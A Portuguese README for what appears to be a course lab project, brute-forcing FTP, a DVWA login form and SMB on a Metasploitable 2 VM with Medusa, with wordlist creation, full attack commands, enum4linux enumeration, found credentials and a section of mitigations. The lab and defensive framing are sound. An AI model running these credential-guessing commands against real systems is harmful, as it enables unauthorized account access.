# desafio_brute_force_com_medusa_DIO
Projeto de Simulação de Ataques de Força Bruta com Kali Linux e Medusa
Descrição do Projeto
Este projeto demonstra técnicas de força bruta em ambientes controlados usando Kali Linux e a ferramenta Medusa, com foco em serviços como FTP, HTTP (DVWA) e SMB. O objetivo é compreender vulnerabilidades comuns e praticar medidas de prevenção em um ambiente seguro de laboratório.

Estrutura do Ambiente
Máquina Atacante: Kali Linux

Máquina Alvo: Metasploitable 2

Configuração de Rede: Rede interna (host-only) no VirtualBox

Endereço IP do Alvo: 192.168.56.102

Serviços Identificados no Alvo
Conforme o scan Nmap realizado:

Porta	Serviço	Versão
21/tcp	FTP	vsftpd 2.3.4
22/tcp	SSH	OpenSSH 4.7p1
80/tcp	HTTP	Apache httpd 2.2.8
139/tcp	SMB	Samba smbd 3.X-4.X
445/tcp	SMB	Samba smbd 3.X-4.X
Ataques Realizados
1. Força Bruta em Serviço FTP
Preparação das Wordlists
bash
# Criando lista de usuários
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt

# Criando lista de senhas
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
Execução do Ataque com Medusa
bash
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M ftp -t 6
Resultado
Credenciais válidas encontradas: msfadmin:msfadmin

Acesso bem-sucedido ao servidor FTP

Validação do Acesso
bash
ftp 192.168.56.102
Name: msfadmin
Password: msfadmin
# Login successful
2. Força Bruta em Formulário Web (DVWA)
Comando Medusa para HTTP
bash
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M http \
-m PAGE:*/dvwa/login.php* \
-m FORM:'username=*USER*&password=*PASS*&Login=Login' \
-m *"FAIL=Login failed" -t 10
3. Password Spraying em SMB
Enumeração de Usuários SMB
bash
enum4linux -U 192.168.56.102
Ataque de Força Bruta SMB
bash
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M smbnt
Análise de Vulnerabilidades Identificadas
Serviço FTP (vsftpd 2.3.4)
Vulnerabilidade: Versão antiga com vulnerabilidades conhecidas

Risco: Backdoor conhecida na versão 2.3.4

Mitigação: Atualizar para versão mais recente

Serviço SSH (OpenSSH 4.7p1)
Vulnerabilidade: Versão desatualizada

Risco: Vulnerabilidades de descobertas antigas

Mitigação: Atualizar OpenSSH

Serviço HTTP (Apache 2.2.8)
Vulnerabilidade: Servidor web desatualizado

Risco: Múltiplas vulnerabilidades conhecidas

Mitigação: Atualizar Apache e aplicações web

Serviço Samba (3.X-4.X)
Vulnerabilidade: Configuração permissiva

Risco: Acesso anônimo possível

Mitigação: Restringir compartilhamentos e implementar autenticação forte

Medidas de Mitigação Recomendadas
1. Políticas de Senha Fortes
Implementar senhas complexas (mínimo 12 caracteres)

Exigir combinação de maiúsculas, minúsculas, números e símbolos

Implementar bloqueio de conta após tentativas falhas

2. Proteção Contra Força Bruta
Fail2ban para bloquear IPs maliciosos

Rate limiting em serviços de autenticação

Autenticação de dois fatores

3. Hardening de Serviços
Atualizar todos os softwares para versões mais recentes

Desabilitar serviços desnecessários

Implementar logs e monitoramento

4. Configurações Específicas por Serviço
FTP
Usar SFTP/FTPS instead of plain FTP

Restringir usuários com acesso FTP

Implementar chroot para usuários FTP

SSH
Desabilitar login root

Usar autenticação por chave SSH

Alterar porta padrão

SMB
Desabilitar SMBv1

Restringir compartilhamentos anônimos

Implementar autenticação de domínio

Ferramentas Utilizadas
Kali Linux: Sistema operacional de segurança

Medusa: Ferramenta de força bruta

Nmap: Scanner de rede

vsftpd: Servidor FTP vulnerável

DVWA: Aplicação web vulnerável

Conclusões
Este projeto demonstrou a importância de:

Manter sistemas atualizados

Implementar políticas de senha robustas

Monitorar tentativas de acesso

Utilizar ferramentas de segurança proativamente

Realizar testes de penetração regularmente

Próximos Passos
Explorar outras ferramentas de força bruta (Hydra, Ncrack)

Testar em outros serviços (MySQL, PostgreSQL, RDP)

Desenvolver scripts de automação para testes

Implementar medidas defensivas aprendidas

Nota: Este projeto foi realizado em ambiente controlado para fins educacionais. Todas as técnicas devem ser utilizadas apenas em sistemas onde você tem autorização explícita para testar.
